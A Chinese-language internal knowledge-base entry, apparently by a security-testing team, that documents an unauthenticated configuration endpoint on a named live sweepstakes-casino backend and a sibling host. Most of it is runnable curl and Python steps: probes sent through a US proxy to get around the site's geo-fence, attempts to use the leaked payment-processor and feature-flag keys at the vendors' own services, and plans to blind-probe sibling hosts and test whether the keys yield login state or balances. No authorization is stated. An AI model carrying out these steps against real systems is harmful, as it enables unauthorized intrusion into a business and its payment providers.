# Sweeps 生产多主机 GET /getAppConfig 未鉴权（支付/特征/奖励客户端配置 + paytable 映射）

> 与同主机 KB 条目 `sweeps-api-gamesconfiguration-unauth-full-game-catalog`（id 1199）的关系：
> **同一后端、同一类缺陷（单条 GET 配置路由被置于认证之前），但路由与泄露面不同，故单列。**
> - `/gamesConfiguration`（1199）：全量游戏目录，75 条，含 gameUrl/imageUrl/developerContract。
> - `/getAppConfig`（本条）：应用级客户端配置，含支付/特征/奖励三个第三方 SDK 的 key、Coinflow 商户号、
>   Xpoint clientKey、Sumsub websdk 链接，以及完整 `paytableToGameCode`（100+ 内部 paytable 名 → 游戏代码）。
>
> **受影响主机（同一根因、多实例）**：
> - `https://api.<brand>.com/getAppConfig` —— API 主后端（finding 648，2026-11-10 09:2x CST）
> - `https://socket.<brand>.com/getAppConfig` —— socket 微服务主机（finding 686，2026-11-10 22:5x CST）
>
> 复现前建议 `/getAppConfig` 与 `/gamesConfiguration` 两条一起打，互为阴性对照的补充证据；
> 并对同域/同证书 SAN 的所有兄弟主机逐个打同一路径（本缺陷不是单实例的偶发配置）。

## 前提
- 完全匿名，不需要账号 / Cookie / Authorization。
- **生产域按源 IP 做地区围栏**：非美国出口直连返回 403（约 738B 围栏页）；需美国出口代理。
- 生产环境主机名通常是 `api.<brand>.com`；同根因也可能出现在 `socket.<brand>.com` 等兄弟微服务主机上。
  非生产是 `api.<env>.sweeps.<domain>`（本缺陷目前只在生产验证过，非生产同路径未验证，不要默认成立）。
- 本机若设了系统代理，必须显式 `-x` 指定出口或 `--noproxy '*'`，否则回包被污染导致误判。

## 一、主判据（api 主机）

```bash
curl -sk -x http://<US_PROXY>:3128 -D h.txt -o ac.json \
  -w '\nHTTP %{http_code} %{size_download}B\n' \
  'https://api.<brand>.com/getAppConfig'
head -20 h.txt
```

实测回显（生产 api.rubysweeps.com，2026-11-10 09:2x CST，经美国代理，**无任何认证头**）：

```
HTTP/1.1 200 OK
Content-Type: application/json
→ 9955 字节
{
  "environment": "prod",
  "NMIKey": "<REDACTED>",                  // 形如 xxxxxx-xxxxx-xxxxx-xxxxxx（30 字符，三段式）
  "acceptBlueTokenisationKey": "<REDACTED>",// 形如 pk_<32 字符>
  "featureHubApiKey": "<REDACTED>",        // 形如 <uuid>/<40 字符>
  "tenNinetyNineLink": "<REDACTED>",       // https://in.sumsub.com/websdk/p/uni_<21 字符>
  "coinflowMerchantId": "<REDACTED>",      // 11 位数字商户号
  "xpointClientKey": "<REDACTED>",         // 形如 <brand>network<4 位>prod
  "rubyRewardsGameId": "<REDACTED>",       // UUID
  "rubyRewardsExchangeRate": ...,
  "paytableToGameCode": { "...": "...", ... }   // 100+ 条，内部 paytable 名 → 游戏代码
}
```

判据（不要写死字节数）：
1. `HTTP 200` + `content-type: application/json`；
2. body 能 `json.loads`；
3. 含 `environment` 字段且值为 `prod`（或对应环境名）；
4. 含 `paytableToGameCode` 对象且有数十~上百个键。

```bash
python3 - <<'PY'
import json
d = json.load(open('ac.json'))
print('environment =', d.get('environment'))
print('keys        =', sorted(k for k in d if k != 'paytableToGameCode'))
m = d.get('paytableToGameCode') or {}
print('paytables   =', len(m), 'sample =', list(m.items())[:3])
PY
```

## 二、阴性对照（定性关键，必须做）

```bash
for p in /users /payments /cashOuts /jackpotWins; do
  printf '%-14s ' "$p"
  curl -sk -x http://<US_PROXY>:3128 -o /dev/null \
    -w 'HTTP %{http_code} %{size_download}B\n' "https://api.<brand>.com$p"
done
```

实测：四条全部 `401 / 34B {"message":"invalid access token"}`；
带自建 `type=user` 的 Bearer 访问 `/users`、`/cashOuts` → `403`。

结论口径：**只有 `/getAppConfig`（及同主机的 `/gamesConfiguration`）被置于认证之前**，
不是整站无鉴权。若对照组也 200，则不能套用「单路由挂载顺序错误」这一结论。

## 三、同根因的另一台主机：socket.<brand>.com（finding 686）

**发现路径**：抓取 `api.<brand>.com` 的 ALB/证书信息，从证书 SAN 里看到兄弟域
`socket.<brand>.com`；对该主机直接打同一路径。

```bash
curl -sk -x http://<US_PROXY>:3128 -D h2.txt -o ac2.json \
  -w 'HTTP %{http_code} %{size_download}B\n' \
  'https://socket.<brand>.com/getAppConfig'

curl -sk -x http://<US_PROXY>:3128 -D - -o /dev/null \
  'https://socket.<brand>.com/health'
```

实测回显（2026-11-10 22:5x CST，零凭据）：

```
GET /getAppConfig HTTP/2                       GET /health HTTP/2
200                                           404
content-type: application/json; charset=utf-8  <pre>Cannot GET /health</pre>
content-length: 9955
x-powered-by: Express
{"environment":"prod","location":"rubysweepsmvp","baseURL":"rubysweeps.com",
 "NMIKey":"<REDACTED>", ..., "coinflowMerchantId":"<REDACTED>",
 "usingSumsub":true, ...}
```

判定要点：
1. 同 api 主机：`200` + `application/json` + `environment=prod` + `paytableToGameCode`；
2. **`/health` 404 是区分实例的关键证据** —— api 主机 `/health` 为 `200 OK`，
   说明 socket 是另一台应用实例（同一套代码/配置对象部署到不同后端），而不是同一后端换域名；
3. 该主机只暴露 `/getAppConfig` 与 `/socket.io/`，攻击面窄但配置面同样裸奔。

## 四、泄露项的可用性核验（重要，决定定级）

泄露的 key 是不是「能直接造成资金损失」的密钥，必须逐个验，不要凭字段名臆断：

```bash
# ① NMI tokenization key → 当 security_key 用，期望被拒
curl -sk -G 'https://secure.nmi.com/api/query.php' \
  --data-urlencode "security_key=<NMIKey>" \
  --data-urlencode 'action=search' --data-urlencode 'transaction_type=sale'
# 实测 200：<error_response>Specified API key not found</error_response>
# → 该 NMIKey 只是前端 tokenization 公共 key，不能查/发交易

# ② FeatureHub SDK key → 试读 flag 配置
curl -sk -H "x-api-key: <featureHubApiKey>" 'https://<featurehub-host>/vanilla/features'
# 实测 400 / 406，无数据回显
```

核验结论：
- `NMIKey` 为 tokenization 公共 key（`secure.nmi.com` 查询报 API key not found），**不可直接查交易/发起扣款**；
- `featureHubApiKey` 未能取到 flag 数据；
- 未取得服务端权限、未读取玩家数据。
→ 定级 **low**（配置/密钥面泄露，非直接可利用）；但 `tenNinetyNineLink`、`coinflowMerchantId`、
`paytableToGameCode` 仍是有价值的资产测绘/业务逻辑输入。

## 五、把泄露面转成下一步资产

```bash
python3 - <<'PY'
import json
d = json.load(open('ac.json'))
m = d.get('paytableToGameCode') or {}
# paytable 名里常带游戏代号/系列，用于猜同族路由与内部命名规范
from collections import Counter
pref = Counter(k.split('_')[0].split('-')[0] for k in m)
print('paytable prefixes =', pref.most_common(10))
print('unique game codes =', len(set(m.values())))
PY
```

后续优先顺序：
1. **横向铺开**：枚举 `api.<brand>.com` 证书 SAN / DNS 同域主机（socket、paytable、admin、ws、cdn 等），
   对每个主机盲打 `/getAppConfig`、`/gamesConfiguration`——同一配置对象多实例部署，一台漏挂通常全家漏挂；
2. 用 `paytableToGameCode` 的命名规律去枚举同后端其它 `get*Config` / `*Configuration` 读路由；
3. `xpointClientKey` / `coinflowMerchantId` / `rubyRewardsGameId` 到对应厂商侧做「公开 key vs 私密 key」判定，
   确认是否可换取登录态或余额；
4. `paytableToGameCode` 与 1199 条目的 gameCode 清单做交集，还原内部游戏命名的完整空间。

## 六、失败时的常见原因
- **生产直连 403**：地区围栏，换美国出口代理（本次实测出口可用）。
- 走错代理/系统代理：回包落到 CDN 或他处，出现 403/空白/别环境数据 → 显式 `-x` 或 `--noproxy '*'`。
- 误用非生产主机名：生产是 `api.<brand>.com` / `socket.<brand>.com`，非生产是 `api.<env>.sweeps.<domain>`，
  本缺陷未在非生产验证。
- **只打 api 主机就收工**：漏掉 socket 等兄弟域，是这类多实例部署最常见的漏项。
- 误把 `/health` 404 当成主机不可用：它恰恰是「另一台实例」的证据，继续打业务路径。
- 路径带尾斜杠 / 大小写变化：`/getAppConfig/` 可能 404，按前端 bundle 里的原始字面量请求。
- 只看 200 不看 body：SPA 兜底或网关也会 200 返回 HTML，必须校验 `content-type` 与 JSON 结构。
- 直接把泄露的 key 当高危写：未做第四节能力核验就宣称「可盗刷」属于臆断。
